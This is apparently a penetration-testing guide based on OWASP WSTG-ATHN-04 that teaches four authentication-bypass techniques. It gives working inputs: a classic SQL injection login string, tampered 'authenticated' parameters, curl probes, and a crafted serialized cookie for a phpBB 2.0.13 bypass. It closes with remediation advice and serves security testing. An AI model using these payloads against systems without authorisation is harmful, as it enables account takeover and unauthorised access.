## 🎯 What This Test Is For

Sometimes login pages LOOK secure — but the app only checks credentials AT the login page, not on every protected page/action after it. If you can skip login entirely and jump straight to a protected page, tamper with a parameter, guess a session ID, or slip past auth with SQLi, the whole login form was just theater. Goal is to **confirm authentication is actually enforced everywhere it needs to be, not just at the front door.**

> 🔥 A login page can be perfectly secure and the app STILL be fully bypassable — because the bug isn't in the login form, it's in what happens _after_ it (or what doesn't get checked at all).

---

## 🧩 4 Classic Bypass Techniques

```
1️⃣ Direct Page Request (forced browsing)
2️⃣ Parameter Modification (tamper an "authenticated" flag)
3️⃣ Session ID Prediction (guess a valid session)
4️⃣ SQL Injection (break the login query logic itself)
```

---

## 🕵️ Technique 1 — Direct Page Request (Forced Browsing)

Some apps only enforce auth checks on the **login page itself**, forgetting to check on the protected pages behind it.

```
1. Note the URL of a protected page (e.g. /admin/dashboard.asp)
2. Log out completely (clear cookies/session)
3. Paste the protected URL directly into the address bar
4. Does it load anyway, with no redirect to login?
   → auth bypass confirmed
```

> This is the simplest bypass to test — always try it first, on every distinct protected page/route you find.

---

## 🕵️ Technique 2 — Parameter Modification

Some apps track "logged in" status via a simple parameter instead of a real server-side session check.

```
Original:  http://site.com/page.asp?authenticated=no
Tampered:  http://site.com/page.asp?authenticated=yes
```

```
GET /page.asp?authenticated=yes HTTP/1.0

HTTP/1.1 200 OK
<H1>You Are Authenticated</H1>
```

> This flag can live in the **URL**, a hidden **form field**, or a **cookie** — check all three. Use Burp/proxy to tamper form POST data and cookies, not just the visible URL bar.

```
Things to try tampering:
authenticated=no  → authenticated=yes
isLoggedIn=false  → isLoggedIn=true
role=guest        → role=user
loggedin=0        → loggedin=1
```

---

## 🕵️ Technique 3 — Session ID Prediction

If session IDs follow a **predictable pattern**, you can guess a valid one belonging to someone else and hijack their session — no credentials needed.

```
Watch how the session cookie value changes across multiple logins:

Fully predictable (linear increase):
  session=10234
  session=10235
  session=10236   ← easy to guess next value

Partially predictable (only part of the value changes):
  a3f9_00012_x8k2
  a3f9_00013_x8k2   ← only the middle segment changes
                       → narrows brute force to just that segment
```

**How to test:**

```
1. Log in/out repeatedly (or create multiple test accounts)
2. Record the session ID/cookie value each time
3. Look for a pattern: sequential? timestamp-based? partially static?
4. If a pattern exists → attempt to predict/brute-force a valid session
```

---

## 🕵️ Technique 4 — SQL Injection (Auth Bypass via Login Form)

Classic technique — a poorly sanitized login query can be broken to always evaluate true.

```
Username: admin' OR '1'='1' --
Password: (anything)
```

If the backend builds a raw query like:

```sql
SELECT * FROM users WHERE username='$user' AND password='$pass'
```

The injected input turns it into a query that's always true, logging you in without valid credentials.

> Full technique details covered separately under Injection testing (WSTG-INPV) — this section just flags it as a valid auth-bypass vector.

---

## ⚪ Gray-Box Testing — Source Code Review

If you have access to source (via a prior vuln, leaked repo, or open-source app), look for **logic flaws in the auth check itself.** **Real example — phpBB 2.0.13 authentication bypass:**

```php
$sessiondata = unserialize(stripslashes($HTTP_COOKIE_VARS[$cookiename.'_data']));
...
if (md5($password) == $row['user_password'] && $row['user_active']) {
    $autologin = (isset($HTTP_POST_VARS['autologin'])) ? TRUE : 0;
}
```

The bug: in PHP, comparing a **string to a boolean** (like `1` vs `TRUE`) can evaluate as true. By crafting a cookie value like:

```
a:2:{s:11:"autologinid";b:1;s:6:"userid";s:1:"2";}
```

An attacker could get `unserialize()` to set values that satisfy the loose comparison — bypassing the password check entirely, no valid MD5 hash needed.

> 🔑 Takeaway: type-juggling and loose comparisons (`==` vs `===` in PHP, similar issues in other languages) are a recurring source of real auth-bypass bugs — worth specifically hunting for in code review.

---

## 🛠️ Full Test Checklist

```bash
# 1. Direct page request — log out, hit protected URLs directly
curl -i https://target.com/admin/dashboard

# 2. Parameter tampering — try common auth-flag params
curl -i "https://target.com/page?authenticated=yes"
curl -i "https://target.com/page?isLoggedIn=true"
# Also check hidden form fields and cookies via Burp

# 3. Session ID analysis — log in multiple times, diff the session values
# Look for sequential/predictable patterns

# 4. SQL injection on login form
Username: admin' OR '1'='1' --
Password: anything

# 5. Source code review (if available)
grep -rn "unserialize\|==.*password\|md5(" ./src

# 6. Repeat direct-page-request test against EVERY distinct protected
#    route/page, not just one — auth checks are often inconsistent
#    across different pages/endpoints in the same app
```

---

## 💡 Bug Bounty Relevance

| Finding                                                          | Severity         |
| ---------------------------------------------------------------- | ---------------- |
| Protected page fully accessible via direct URL, no auth check    | 🔴 Critical      |
| Auth bypass via simple parameter tampering (authenticated=yes)   | 🔴 Critical      |
| SQL injection bypasses login form entirely                       | 🔴 Critical      |
| Predictable session IDs allow session hijacking                  | 🔴 Critical      |
| Type-juggling/loose-comparison bug in auth logic (source review) | 🔴 Critical      |
| Auth consistently enforced server-side on every route/parameter  | ✅ Not vulnerable |

---

## ⚡ Quick Wins — Always Try First

```
- Log out → paste protected page URL directly into browser
- Tamper authenticated / isLoggedIn / role params via Burp
- Try admin' OR '1'='1' -- on any login form
- Log in/out a few times, compare session ID values for patterns
- Check cookies for auth-status flags (not just session IDs)
```

---

## 🔧 Remediation

- Enforce authentication checks **server-side on every protected route**, never rely on a single login-page gate
- Never trust client-supplied "authenticated" flags (URL, form, or cookie) — always verify against server-side session state
- Use cryptographically random, unpredictable session IDs (sufficient length + entropy)
- Use parameterized queries / prepared statements to eliminate SQL injection in auth logic
- Avoid loose type comparisons in security-critical logic (e.g. use `===` in PHP, not `==`)

---

_Source: OWASP WSTG v4.2 — WSTG-ATHN-04_